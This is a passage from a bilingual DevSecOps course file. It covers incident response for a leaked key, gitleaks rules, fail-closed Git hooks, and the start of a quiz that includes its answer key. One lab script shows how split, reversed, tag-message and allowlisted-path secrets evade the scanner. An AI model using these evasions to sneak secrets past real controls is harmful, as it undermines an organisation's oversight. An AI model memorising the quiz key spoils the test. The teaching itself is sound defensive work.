step(&#96;thử: khoá cũ &#36;{oldCode}, khoá mới &#36;{newCode}&#96;);
if (oldCode !== 401 || newCode !== 200) throw new Error('CHƯA khống chế được');

// 5. Kiểm kê: mọi commit (kể cả lời nhắn) và mọi tệp trên đĩa
const places = new Set();
for (const sha of git('rev-list', '--all').trim().split('&#92;n')) {
  if (git('log', '-1', '--format=%B', sha).includes(leaked)) places.add(&#96;message:&#36;{sha.slice(0, 7)}&#96;);
  const files = git('diff-tree', '--root', '-r', '--no-commit-id', '--name-only', '--diff-filter=AMR', sha);
  for (const f of files.split('&#92;n').filter(Boolean)) {
    if (git('show', &#96;&#36;{sha}:&#36;{f}&#96;).includes(leaked)) places.add(&#96;history:&#36;{f}&#96;);
  }
}
for (const rel of fs.readdirSync(lab, { recursive: true })) {
  const parts = rel.split(path.sep);
  if (parts.includes('.git') || parts[0] === 'server.git') continue;   // đã quét bằng lịch sử
  const file = path.join(lab, rel);
  if (fs.statSync(file).isFile() &amp;&amp; fs.readFileSync(file, 'utf8').includes(leaked)) places.add(&#96;disk:&#36;{parts.join('/')}&#96;);
}

// 6. Hồ sơ sự cố: có vân tay, không có khoá
const revoked = api.events().find((e) =&gt; e.type === 'revoke' &amp;&amp; e.fp === fp);
fs.mkdirSync(path.join(lab, 'evidence'), { recursive: true });
fs.writeFileSync(path.join(lab, 'evidence', 'su-co.json'), JSON.stringify({
  secret: alert.secret, fingerprint: fp, revokedAt: revoked.at,
  places: [...places].sort(), unknownSources,
  notDone: ['dọn lịch sử (sau khi báo cả nhóm)', 'xoá log CI cũ', 'xem dữ liệu nguồn lạ đã gửi hoặc đọc'],
}, null, 2) + '&#92;n');
step(&#96;hồ sơ: evidence/su-co.json (&#36;{places.size} chỗ còn bản sao, &#36;{unknownSources.length} nguồn lạ)&#96;);</code></pre>
<ul>
<li>Khoá được đọc từ commit mà cảnh báo chỉ và chỉ nằm trong bộ nhớ.</li>
<li><code>revoke</code> hỏng thì ném lỗi, script dừng, <code>.env</code> chưa bị đụng.</li>
<li>Nhật ký được đọc trước khi script tự gọi thử, và địa chỉ quen được loại ra.</li>
<li>Tệp tạm <code>.env.tmp</code> chứa khoá mới. Lỗi khi ghi hoặc đổi tên thì <code>finally</code> xoá nó. Nếu tiến trình bị giết ngang (mất điện, <code>kill -9</code>) thì không dòng nào kịp chạy, nên <code>.gitignore</code> của lab ghi <code>.env*</code> để <code>git add -A</code> không gom nó vào. Ở dự án thật cũng làm vậy, thêm <code>!.env.example</code> nếu bạn commit tệp mẫu.</li>
<li><code>notDone</code> ghi thẳng phần chưa làm. Hồ sơ trung thực quan trọng hơn hồ sơ đẹp.</li>
</ul>
<p><code>loi-giai/gitleaks.toml</code>:</p>
<pre><code class="language-text">title = "LabFlow secret rules"

[extend]
useDefault = true

[[rules]]
id = "labflow-device-key"
description = "LabFlow device ingest key"
regex = '''&#92;b(lfd_[0-9a-f]{32})&#92;b'''
secretGroup = 1
# khoá mẫu toàn số 0 có entropy thấp nên không bị tính
entropy = 2.5
keywords = ["lfd_"]</code></pre>
<p><code>loi-giai/pre-commit</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# .git/hooks/pre-commit — soi phần đã git add; máy quét hỏng cũng chặn
set -u
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
log=$(gitleaks git --pre-commit --staged --config "$here/gitleaks.toml" &#92;
  --redact --verbose --no-banner --no-color --log-level warn --exit-code 7 2&gt;&amp;1)
status=$?
[[ -z $log ]] || printf '%s&#92;n' "$log" &gt;&amp;2
# gitleaks 8.30.1 có thể thoát 0 dù git bên trong nó lỗi, nên phải đọc cả dòng ERR
if [[ $status != 0 || $log == *" ERR "* ]]; then
  echo "pre-commit: blocked (secret found, or the scanner failed)" &gt;&amp;2
  exit 1
fi</code></pre>
<p><code>loi-giai/pre-receive</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# hooks/pre-receive trên máy chủ — quét ĐÚNG phần đang được đẩy, bằng cấu hình của máy chủ
set -uo pipefail
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
opts=(--config "$here/gitleaks.toml" --gitleaks-ignore-path "$here" --ignore-gitleaks-allow
  --redact --no-banner --no-color --log-level warn --exit-code 7)

reject() {
  echo "pre-receive: REJECTED - $1" &gt;&amp;2
  exit 1
}

# gitleaks 8.30.1 có thể thoát 0 dù git bên trong nó lỗi, nên phải đọc cả dòng ERR
scan() {
  local log status
  log=$(gitleaks "$@" "&#36;{opts[@]}" 2&gt;&amp;1)
  status=$?
  [[ -z $log ]] || printf '%s&#92;n' "$log" &gt;&amp;2
  [[ $status == 0 &amp;&amp; $log != *" ERR "* ]]
}

while read -r old new ref; do
  [[ $new =~ ^0+$ ]] &amp;&amp; continue # xoá ref: không có gì mới để quét
  if [[ $old =~ ^0+$ ]]; then range=("$new" --not --all); else range=("$old..$new"); fi
  # 1) nội dung của từng commit mới
  scan git . --log-opts="--diff-merges=first-parent &#36;{range[*]}" ||
    reject "secret or scanner error in $ref"
  # 2) lời nhắn commit: gitleaks git không đọc chúng
  git log --format=%B "&#36;{range[@]}" | scan stdin ||
    reject "secret or scanner error in commit messages of $ref"
done</code></pre>
<p>Cấu hình và hook ở máy chủ nằm trong <code>server.git/hooks/</code>, nơi người đẩy không sửa được bằng một lần push. Hai lượt quét vì có hai loại nội dung: thay đổi trong tệp và lời nhắn commit.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “gitleaks thoát 0 nghĩa là đã quét và sạch”.</strong> Với gitleaks 8.30.1, khi lệnh <code>git</code> bên trong nó lỗi, nó in dòng <code>ERR</code>, quét được 0 commit, báo “no leaks found” và <em>vẫn thoát 0</em>, dù đã đặt <code>--exit-code 7</code>. Hook chỉ xét mã thoát sẽ mở cửa. Thử trên hiện trường của lab:</p></div>
<div class="out">$ gitleaks git tmp/dso26-lab/labflow --log-opts="0000000000000000000000000000000000000001..HEAD" --no-banner --no-color --exit-code 7; echo "exit=$?"
9:15PM ERR [git] fatal: Invalid revision range 0000000000000000000000000000000000000001..HEAD
9:15PM INF Unknown SCM platform. Use --platform to include links in findings. host=
9:15PM ERR error="stderr is not empty"
9:15PM INF 0 commits scanned.
9:15PM INF scanned ~0 bytes (0) in 45.5ms
9:15PM INF no leaks found
exit=0</div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bên trong</span><span class="lz-t">git lỗi</span><span class="lz-d">gitleaks không nhận được gì để quét.</span></div><div class="lz-step"><span class="lz-k">gitleaks</span><span class="lz-t">in ERR, thoát 0</span><span class="lz-d">Nhìn mã thoát thì giống hệt “sạch”.</span></div><div class="lz-step"><span class="lz-k">Hook</span><span class="lz-t">đọc cả log</span><span class="lz-d">Thấy <code>ERR</code> thì chặn.</span></div></div>
<p>Vì thế cả <code>pre-commit</code> và <code>pre-receive</code> ở trên đều chặn khi mã thoát khác 0 <strong>hoặc</strong> log có dòng <code>ERR</code>. K18 <em>không</em> phủ kiểu hỏng này, vì gitleaks giả của nó thoát 1. K20 phủ bằng cách làm cho <code>git diff</code> và <code>git log -p</code> lỗi thật. Giới hạn còn lại: K20 chỉ tạo một kiểu lỗi; phép kiểm dựa vào cách gitleaks 8.30.1 viết log, nên nâng phiên bản thì chạy lại máy chấm; và một cảnh báo của git bị gitleaks ghi thành <code>ERR</code> cũng sẽ làm hook chặn. Một cách khác cho <code>pre-receive</code> là tự chạy git trước khi quét: <code>git log -p -U0 --diff-merges=first-parent "&#36;{range[@]}" &gt;/dev/null || reject "git failed"</code>; cách này chỉ bắt được lỗi mà lệnh chạy riêng đó cũng gặp.</p>
<pre><code class="language-bash">node 03-cham.mjs loi-giai</code></pre>
<div class="out">PASS K01 khoá đã lộ bị từ chối
PASS K02 khoá mới chạy được, .env giữ dòng khác, quyền 600
PASS K03 màn hình không in khoá nào
PASS K04 bằng chứng không chứa khoá nào
PASS K05 thu hồi là thao tác đầu tiên
PASS K06 kiểm kê đúng bốn chỗ còn bản sao
PASS K07 chỉ ra đúng nguồn lạ trong nhật ký
PASS K08 chạy lại không cấp thêm khoá
PASS K09 thu hồi hỏng: thoát khác 0, chưa đụng gì
PASS K10 cấp khoá hỏng giữa chừng: chạy lại thì xong
PASS K11 script ứng cứu không viết lại lịch sử
PASS K12 pre-commit chặn khoá thiết bị mới
PASS K13 máy chủ chặn dù đã --no-verify
PASS K14 máy chủ chặn khoá nằm trong lời nhắn commit
PASS K15 chú thích gitleaks:allow không mở được cửa máy chủ
PASS K16 thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua
PASS K17 quy tắc mặc định vẫn còn
PASS K18 gitleaks hỏng thì commit và push đều bị chặn
PASS K19 máy chủ chặn cả khi đẩy nhánh mới
PASS K20 git bên trong gitleaks lỗi thì commit và push đều bị chặn
KẾT QUẢ: 20/20</div>
<p>Xem một lượt ứng cứu thật sự in gì, rồi chạy lại lần hai. <code>05-chay-loi-giai.mjs</code>:</p>
<pre><code class="language-javascript">// Chạy lời giải một lượt trên hiện trường mới, in hồ sơ, rồi chạy lại lần hai.
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, sh } from './01-dung-lab.mjs';

const { lab } = buildLab('tmp/dso26-lab');
const run = () =&gt; process.stdout.write(sh('.', 'node', ['loi-giai/ung-cuu.mjs', lab]).stdout);
run();
console.log('--- evidence/su-co.json');
process.stdout.write(fs.readFileSync(path.join(lab, 'evidence', 'su-co.json'), 'utf8'));
console.log('--- chạy lại lần hai');
run();</code></pre>
<pre><code class="language-bash">node 05-chay-loi-giai.mjs</code></pre>
<div class="out">14:14:00  khoá 03435d29dcff: vừa thu hồi
14:14:00  đã cấp khoá mới f388674de461, ghi vào .env
14:14:00  thử: khoá cũ 401, khoá mới 200
14:14:00  hồ sơ: evidence/su-co.json (4 chỗ còn bản sao, 1 nguồn lạ)
--- evidence/su-co.json
{
  "secret": "DEVICE_INGEST_KEY",
  "fingerprint": "03435d29dcff",
  "revokedAt": "2026-12-08T14:14:00.864Z",
  "places": [
    "disk:ci-logs/run-42.txt",
    "history:docs/note.md",
    "history:scripts/ping.sh",
    "message:138e760"
  ],
  "unknownSources": [
    "198.51.100.77"
  ],
  "notDone": [
    "dọn lịch sử (sau khi báo cả nhóm)",
    "xoá log CI cũ",
    "xem dữ liệu nguồn lạ đã gửi hoặc đọc"
  ]
}
--- chạy lại lần hai
14:14:01  khoá 03435d29dcff: đã thu hồi từ trước
14:14:01  thử: khoá cũ 401, khoá mới 200
14:14:01  hồ sơ: evidence/su-co.json (4 chỗ còn bản sao, 1 nguồn lạ)</div>
<p>Bốn chỗ còn bản sao, không phải năm: <code>.env</code> đã mang khoá mới. Nhật ký cho thấy <code>198.51.100.77</code> đã gọi thành công, nên câu chuyện chưa kết thúc ở việc xoay khoá: phải xem địa chỉ đó đã gửi số đo giả hay đọc được gì. (Địa chỉ trong lab thuộc dải dành cho tài liệu, không phải máy thật.)</p>
<p>Trong dự án thật còn một bước mà lab không có: ứng dụng đang chạy phải được tạo lại để nhận biến mới. Với Docker Compose, <code>docker compose restart</code> không áp thay đổi biến môi trường; xem bài 2.5.</p>
<h4>Cửa này vẫn để lọt gì</h4>
<p><code>06-gioi-han.mjs</code> thử bốn thứ lách được và một đối chứng với hook tham khảo. Ca đầu thử cả <code>pre-commit</code> lẫn <code>pre-receive</code>; các ca sau chỉ thử máy chủ.</p>
<pre><code class="language-javascript">// Bốn thứ cổng THAM KHẢO vẫn để lọt. Mọi khoá đều giả, ghép lúc chạy.
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, git, sh, write } from './01-dung-lab.mjs';
import { newKey } from './nha-cung-cap.mjs';

const s = buildLab('tmp/dso26-gioi-han');
const hooks = path.join(s.server, 'hooks');
for (const f of ['pre-receive', 'gitleaks.toml']) fs.copyFileSync(path.join('loi-giai', f), path.join(hooks, f));
fs.chmodSync(path.join(hooks, 'pre-receive'), 0o755);

const result = (label, ref) =&gt; {
  const ok = sh(s.repo, 'git', ['push', '-q', 'origin', ref]).status === 0;
  console.log(&#96;&#36;{ok ? 'ĐẨY ĐƯỢC' : 'BỊ CHẶN '}  &#36;{label}&#96;);
};
const commit = (file, text) =&gt; {
  write(path.join(s.repo, file), text);
  git(s.repo, 'add', '-A');
  git(s.repo, 'commit', '-qm', 'thu');
};

// pre-commit tham khảo chỉ cài cho ca đầu
const local = path.join(s.repo, '.git', 'hooks');
for (const f of ['pre-commit', 'gitleaks.toml']) fs.copyFileSync(path.join('loi-giai', f), path.join(local, f));
fs.chmodSync(path.join(local, 'pre-commit'), 0o755);
write(path.join(s.repo, 'package-lock.json'), &#96;{ "note": "&#36;{newKey()}" }&#92;n&#96;);
git(s.repo, 'add', '-A');
const committed = sh(s.repo, 'git', ['commit', '-qm', 'thu']).status === 0;
console.log(&#96;&#36;{committed ? 'COMMIT ĐƯỢC' : 'BỊ CHẶN '}  khoá trong package-lock.json (pre-commit)&#96;);
result('khoá trong package-lock.json (pre-receive)', 'main');
fs.rmSync(path.join(local, 'pre-commit'));

const k = newKey();
commit('src/a.js', &#96;export const k = '&#36;{k.slice(0, 18)}' + '&#36;{k.slice(18)}';&#92;n&#96;);
result('khoá cắt làm hai chuỗi', 'main');
commit('src/b.js', &#96;export const k = '&#36;{[...newKey()].reverse().join('')}';&#92;n&#96;);
result('khoá viết ngược', 'main');
git(s.repo, 'tag', '-a', 'v0.1', '-m', &#96;release &#36;{newKey()}&#96;);
result('khoá trong lời nhắn của tag', 'v0.1');
commit('src/c.js', &#96;export const k = '&#36;{newKey()}';&#92;n&#96;);
result('đối chứng: khoá viết liền', 'main');</code></pre>
<pre><code class="language-bash">node 06-gioi-han.mjs</code></pre>
<div class="out">COMMIT ĐƯỢC  khoá trong package-lock.json (pre-commit)
ĐẨY ĐƯỢC  khoá trong package-lock.json (pre-receive)
ĐẨY ĐƯỢC  khoá cắt làm hai chuỗi
ĐẨY ĐƯỢC  khoá viết ngược
ĐẨY ĐƯỢC  khoá trong lời nhắn của tag
BỊ CHẶN   đối chứng: khoá viết liền</div>
<div class="callout warn"><p>Qua 20/20 nghĩa là hai mươi tình huống này xử đúng, không có nghĩa là đường ống đã an toàn. Quy tắc theo mẫu không thấy khoá bị cắt hay viết ngược; hook này không đọc lời nhắn của tag. Lỗ lớn hơn: với <code>useDefault = true</code>, allowlist đường dẫn mặc định (ví dụ <code>package-lock.json</code>, <code>node_modules/</code>) khiến khoá nằm ở đó lọt cả <code>pre-commit</code> lẫn <code>pre-receive</code>, đúng như <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">bài 2.2</a> đã đo. Kiểm kê trong lời giải cũng so đúng chuỗi, nên bản mã hoá base64 hay tệp nén sẽ lọt, và nó không xét thay đổi chỉ xuất hiện trong commit gộp (merge commit). Biện pháp cuối cùng luôn là khoá sống ngắn và thu hồi được.</p></div>
<p>Cuối cùng, kiểm bốn hook bằng ShellCheck (máy soát lỗi script shell). <code>07-kiem.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Kiểm cú pháp các hook bằng shellcheck thật
set -eu
cd "$(dirname "$0")"
shellcheck loi-giai/pre-commit loi-giai/pre-receive khoi-dau/pre-commit khoi-dau/pre-receive
echo "shellcheck: 4 hook sạch"</code></pre>
<pre><code class="language-bash">chmod +x 07-kiem.sh &amp;&amp; ./07-kiem.sh</code></pre>
<div class="out">shellcheck: 4 hook sạch</div>
<p>ShellCheck không kêu cả với hook khởi đầu. Nó soát cách viết shell, không biết hook của bạn có chặn đúng thứ cần chặn hay không. Việc đó chỉ phép thử hành vi như máy chấm mới trả lời được.</p>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><p>Làm sau khi đã xem lời giải: phá từng biện pháp để biết nó đỡ cho ca nào.</p><ol>
<li>Chép lời giải: <code>mkdir -p pha &amp;&amp; cp loi-giai/* pha/</code>.</li>
<li>Trong <code>pha/pre-receive</code>, xoá cờ <code>--ignore-gitleaks-allow</code>. Đoán ca nào đỏ, rồi chạy <code>node 03-cham.mjs pha</code>. Trả cờ về.</li>
<li>Trong <code>pha/ung-cuu.mjs</code>, đổi <code>'rev-list', '--all'</code> thành <code>'rev-list', 'HEAD'</code>. Đoán, chạy, giải thích chỗ nào bị bỏ sót. Trả lại.</li>
<li>Trong <code>pha/gitleaks.toml</code>, xoá dòng <code>entropy = 2.5</code>. Đoán, rồi chạy.</li>
</ol><p><strong>Đạt khi:</strong> bước 2 chỉ K15 đỏ, bước 3 chỉ K06 đỏ, bước 4 chỉ K16 đỏ (giữ nguyên các thay đổi khác thì mỗi lần in <code>KẾT QUẢ: 19/20</code>), và bạn nói được lý do trước khi nhìn mã.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Incident response (ứng cứu sự cố)</span><span class="v">Các việc làm khi chuyện đã xảy ra, theo thứ tự định sẵn.</span></div>
<div class="kv"><span class="k">Revoke / rotate (thu hồi / xoay khoá)</span><span class="v">Làm khoá cũ hết hiệu lực / thay bằng khoá mới.</span></div>
<div class="kv"><span class="k">Fingerprint (dấu vân tay)</span><span class="v">Mã băm rút gọn để gọi tên một khoá mà không lộ nó.</span></div>
<div class="kv"><span class="k">Idempotent (chạy lại vẫn đúng)</span><span class="v">Chạy một lần hay nhiều lần cho cùng trạng thái cuối.</span></div>
<div class="kv"><span class="k">pre-receive hook (hook trước khi nhận)</span><span class="v">Script ở máy chủ Git; thoát khác 0 thì cả lần push bị từ chối.</span></div>
<div class="kv"><span class="k">Bare repository (kho trần)</span><span class="v">Kho Git không có tệp mở ra, thường dùng làm máy chủ.</span></div>
<div class="kv"><span class="k">Fail closed (hỏng thì đóng)</span><span class="v">Không kiểm được thì không cho qua.</span></div>
</div>
<h3>📌 Tóm tắt</h3>
<ul>
<li>Thu hồi đứng đầu; xoá tệp hay viết lại lịch sử không làm khoá hết mở được cửa.</li>
<li>Script ứng cứu phải hỏi trạng thái trước khi làm, để chạy lại an toàn.</li>
<li>Bản sao nằm cả ngoài tệp hiện tại: lịch sử, lời nhắn, nhánh trên máy chủ, log CI.</li>
<li>Máy quét chỉ thấy dạng nó được dạy; mỗi dạng khoá riêng cần quy tắc và mồi thử.</li>
<li>Hook ở máy nhắc sớm, cửa ở máy chủ mới không tự tắt được; cả hai hỏng thì phải đóng.</li>
<li>Ghi ra phần còn hở. Bài <a href="/courses/devsecops/learn?lessonSlug=dso-2-7-quiz">2.7</a> kiểm tra lại cả chương.</li>
</ul>
<a class="link-card" href="https://git-scm.com/docs/githooks" target="_blank" rel="noopener">
  <span class="lc-ico">🪝</span>
  <span class="lc-body"><span class="lc-title">Git — githooks</span><span class="lc-sub">pre-commit và pre-receive: khi nào chạy, nhận gì qua stdin, mã thoát nghĩa là gì.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">Quy tắc riêng, entropy, allow-list, các lệnh git, dir, stdin.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Vì sao thu hồi trước, và commit cũ còn ở đâu sau khi viết lại lịch sử.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">OWASP — Secrets Management Cheat Sheet</span><span class="lc-sub">Vòng đời bí mật: cấp, xoay, thu hồi, ghi nhật ký, ứng cứu.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.7 — Chapter 2 quiz|||2.7 — Kiểm tra Chương 2",
      slug: "dso-2-7-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám tình huống tổng hợp chương 2: bí mật trong job, allow-list và điểm mù của gitleaks, quét lịch sử, kết quả unknown, push bị chặn, khoá ký đã lộ và đọc nhật ký theo giờ UTC.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.7 · Quiz</span>
<h2>A leaked secret stays dangerous until it is revoked, and a green scan only speaks for what it read</h2>
<p class="lead">Eight situations from lessons 2.1 to 2.5, in lesson order. You will read a workflow, a configuration or a log and pick the next move. You have 12 minutes; aim for 7 out of 8, then reread the lesson named in the explanation of every miss. An intern on a DevOps team (the people who build and run the delivery pipeline) can meet any of these in the first week.</p>
<h3>Self-check before you start</h3>
<ul>
<li>I can say which steps and jobs can reach a secret, and why a masked log (a log that shows ***) proves little.</li>
<li>I can write a gitleaks exception narrow enough that a real password beside it is still blocked.</li>
<li>I can name places a scan does not read: skipped paths, commit messages, other copies.</li>
<li>I can tell verified, unknown and unverified results apart without reading green as clean.</li>
<li>I can repair a rejected push when the key is not in the newest commit.</li>
<li>I can revoke first, then read the usage log over the whole exposure window (from leak to revocation).</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">2.1 · Map</span><span class="lz-t">Who can reach it</span><span class="lz-d">Step, job, disk and log: every use leaves a copy.</span></div>
<div class="lz-step"><span class="lz-k">2.2 · Prevent</span><span class="lz-t">Hook and CI gate</span><span class="lz-d">The hook is early; CI (the shared server that checks each change) catches skipped hooks.</span></div>
<div class="lz-step"><span class="lz-k">2.3 · Search</span><span class="lz-t">History and beyond</span><span class="lz-d">Other branches, messages, images; verification sets priority.</span></div>
<div class="lz-step"><span class="lz-k">2.4 · Block</span><span class="lz-t">At the server</span><span class="lz-d">Push protection; every bypass has a name and a reason.</span></div>
<div class="lz-step"><span class="lz-k">2.5 · Respond</span><span class="lz-t">Revoke, then look</span><span class="lz-d">Report, revoke, check, read logs, clean, add a rule.</span></div></div>
<table><thead><tr><th>Questions</th><th>If you miss them, reread</th></tr></thead><tbody>
<tr><td>1</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">2.1 — Where secrets live</a></td></tr>
<tr><td>2–3</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2 — pre-commit hooks with gitleaks</a></td></tr>
<tr><td>4–5</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3 — Scanning history, TruffleHog</a></td></tr>
<tr><td>6</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4 — Secret scanning and push protection</a></td></tr>
<tr><td>7–8</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">2.5 — The rotate-first playbook</a></td></tr>
</tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Trap — reading "no findings" as "no secret".</strong> A green result describes one command, one rule set and one range of data. It may have skipped a file, a commit message or a result it could not verify. Before you trust it, ask what was read, what was filtered out, and whether a planted fake secret would have turned it red.</p></div>
<div class="note-ct"><p>Take one thing back to your own project. cuongthai.com runs on one VPS (a rented virtual server) with Docker Compose, keeps secrets in an env file there, and its described CI runs lint and type checks only. A small, sufficient start (a suggestion, not a claim about what exists) is a gitleaks hook, one scan job and a list of secret names with the place to revoke each. A dedicated secret manager can wait until more people and machines need them.</p></div>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Scan modes, allow-lists and the condition field behind questions 2 to 4.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitHub code security docs</span><span class="lc-sub">Look up secret scanning and push protection for question 6.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.7 · Kiểm tra</span>
<h2>Bí mật đã lộ còn nguy hiểm tới khi bị thu hồi, và lượt quét xanh chỉ nói được về thứ nó đã đọc</h2>
<p class="lead">Tám tình huống lấy từ bài 2.1 tới 2.5, đúng thứ tự bài. Bạn đọc một workflow (tệp mô tả đường ống), một đoạn cấu hình hay một log rồi chọn bước tiếp theo. Bạn có 12 phút; nhắm 7/8, rồi đọc lại bài được ghi trong lời giải thích của mỗi câu sai. Intern DevOps (thực tập sinh lo đường ống và vận hành) có thể gặp bất kỳ câu nào ngay tuần đầu.</p>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi nói được step và job nào chạm tới được một bí mật, và vì sao log đã che (chỉ hiện ***) chưa chứng minh được gì nhiều.</li>
<li>Tôi viết được ngoại lệ gitleaks đủ hẹp để một mật khẩu thật nằm cạnh đó vẫn bị chặn.</li>
<li>Tôi kể được những chỗ lượt quét không đọc: đường dẫn bị bỏ qua, lời nhắn commit, các bản sao khác.</li>
<li>Tôi phân biệt được kết quả verified, unknown, unverified và không coi xanh là sạch.</li>
<li>Tôi sửa được một lần đẩy bị từ chối khi khoá không nằm ở commit mới nhất.</li>
<li>Tôi thu hồi trước, rồi đọc nhật ký sử dụng trên trọn cửa sổ lộ (từ lúc lộ tới lúc thu hồi).</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">2.1 · Bản đồ</span><span class="lz-t">Ai chạm tới được</span><span class="lz-d">Step, job, đĩa và log: mỗi lần dùng để lại một bản sao.</span></div>
<div class="lz-step"><span class="lz-k">2.2 · Ngăn</span><span class="lz-t">Hook và cổng CI</span><span class="lz-d">Hook chặn sớm; CI (máy chủ chung tự kiểm mỗi thay đổi) bắt người bỏ qua hook.</span></div>
<div class="lz-step"><span class="lz-k">2.3 · Tìm</span><span class="lz-t">Lịch sử và ngoài mã</span><span class="lz-d">Nhánh khác, lời nhắn, image; xác thực để xếp ưu tiên.</span></div>
<div class="lz-step"><span class="lz-k">2.4 · Chặn</span><span class="lz-t">Ở máy nhận</span><span class="lz-d">Push protection; mỗi lần cho qua có tên người và lý do.</span></div>
<div class="lz-step"><span class="lz-k">2.5 · Xử lý</span><span class="lz-t">Thu hồi rồi mới soi</span><span class="lz-d">Báo, thu hồi, kiểm, đọc nhật ký, dọn, thêm quy tắc.</span></div></div>
<table><thead><tr><th>Câu</th><th>Sai thì đọc lại</th></tr></thead><tbody>
<tr><td>1</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">2.1 — Bí mật sống ở đâu</a></td></tr>
<tr><td>2–3</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2 — Hook pre-commit với gitleaks</a></td></tr>
<tr><td>4–5</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3 — Quét lịch sử, TruffleHog</a></td></tr>
<tr><td>6</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4 — Quét bí mật và push protection</a></td></tr>
<tr><td>7–8</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">2.5 — Kịch bản thu hồi trước</a></td></tr>
</tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — đọc “không có phát hiện” thành “không có bí mật”.</strong> Một kết quả xanh chỉ mô tả đúng một lệnh, một bộ quy tắc và một phạm vi dữ liệu. Nó có thể đã bỏ qua một tệp, một lời nhắn commit, hay một kết quả không xác thực được. Trước khi tin, hãy hỏi: nó đã đọc gì, đã lọc bỏ gì, và nếu cài một bí mật giả vào thì nó có đỏ không.</p></div>
<div class="note-ct"><p>Mang một việc về dự án của bạn. cuongthai.com chạy trên một VPS (máy chủ ảo thuê) bằng Docker Compose, bí mật nằm trong tệp env trên đó, và CI theo mô tả hiện trạng chỉ chạy lint và kiểm kiểu. Khởi đầu nhỏ mà đủ (đề xuất, không khẳng định đã làm): một hook gitleaks, một job quét, và một danh sách tên bí mật kèm nơi thu hồi từng cái. Trình quản lý bí mật riêng để tới khi có nhiều người và nhiều máy cần dùng.</p></div>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Các chế độ quét, allow-list và trường condition đứng sau câu 2 tới 4.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/code-security" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu bảo mật mã của GitHub</span><span class="lc-sub">Tra secret scanning và push protection cho câu 6.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "In one job, only the step \"deploy\" receives DEPLOY_SSH_KEY through env; it writes the key to the file deploy_key. A later step in the same job runs a third-party coverage action. The log shows only ***. What is the right assessment?|||Trong một job, chỉ step \"deploy\" nhận DEPLOY_SSH_KEY qua env; step này ghi khoá ra tệp deploy_key. Một step sau, cùng job, chạy action đo độ phủ của bên thứ ba. Log chỉ thấy ***. Đánh giá nào đúng?",
            "options": [
              "Safe: the secret is declared at step level, so the later step cannot reach it|||An toàn: bí mật khai ở cấp step nên step sau không có đường nào chạm tới nó",
              "Safe: the log is fully masked, which shows the value has not left the runner|||An toàn: log đã che kín, chứng tỏ giá trị đó chưa hề rời khỏi máy chạy",
              "Not safe: steps of a job share the disk, so move the third-party step to another job|||Chưa an toàn: các step trong job chung đĩa, nên chuyển step bên thứ ba sang job khác",
              "Not safe: declare the key at workflow level so masking covers every later step|||Chưa an toàn: khai khoá ở đầu workflow để việc che log phủ được mọi step phía sau"
            ],
            "correctIndex": 2,
            "points": 1,
